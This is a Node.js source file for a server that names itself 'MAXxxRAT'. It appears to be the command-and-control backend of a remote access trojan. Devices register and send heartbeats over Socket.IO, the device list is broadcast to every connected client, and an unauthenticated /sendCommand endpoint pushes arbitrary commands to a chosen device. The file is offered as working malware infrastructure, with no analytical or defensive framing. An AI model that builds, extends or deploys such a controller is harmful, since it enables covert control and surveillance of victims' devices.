const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const { v4: uuidv4 } = require('uuid');
const moment = require('moment');

const app = express();
const server = http.createServer(app);

const io = new Server(server, {
  cors: { origin: "*", methods: ["GET", "POST"] }
});

const PORT = process.env.PORT || 5000;
const devices = new Map();

app.use(express.json());

app.get('/', (req, res) => res.send('MAXxxRAT Server Running'));

io.on('connection', (socket) => {
  console.log('New Socket:', socket.id);

  socket.on('register_device', (data) => {
    const id = data.device_id || uuidv4();
    devices.set(id, {
      id: id,
      model: data.model || 'Unknown',
      version: data.version || 'Unknown',
      socket_id: socket.id,
      last_seen: moment().format(),
      status: 'online'
    });
    socket.device_id = id;
    console.log(`✅ Device Registered: ${id}`);
    
    // Force broadcast to all admins
    io.emit('devices_update', Array.from(devices.values()));
  });

  socket.on('heartbeat', (data) => {
    if (data.device_id && devices.has(data.device_id)) {
      const dev = devices.get(data.device_id);
      dev.last_seen = moment().format();
      dev.socket_id = socket.id;
      io.emit('devices_update', Array.from(devices.values()));
    }
  });

  socket.on('disconnect', () => {
    console.log('Device disconnected');
  });
});

// Send Command
app.post('/sendCommand', (req, res) => {
  const { device_id, command, args = {} } = req.body;
  console.log(`Command Request → ${command} for ${device_id}`);

  if (!devices.has(device_id)) {
    return res.json({ status: 'error', message: 'Device not found' });
  }

  const cmdId = uuidv4();
  const newCmd = { id: cmdId, device_id, command, args, status: 'pending' };

  const dev = devices.get(device_id);
  if (dev && dev.socket_id) {
    io.to(dev.socket_id).emit('new_command', newCmd);
    console.log(`✅ Command Sent to Device`);
  }

  res.json({ status: 'success' });
});

server.listen(PORT, () => {
  console.log(`MAXxxRAT Server Running on ${PORT}`);
});
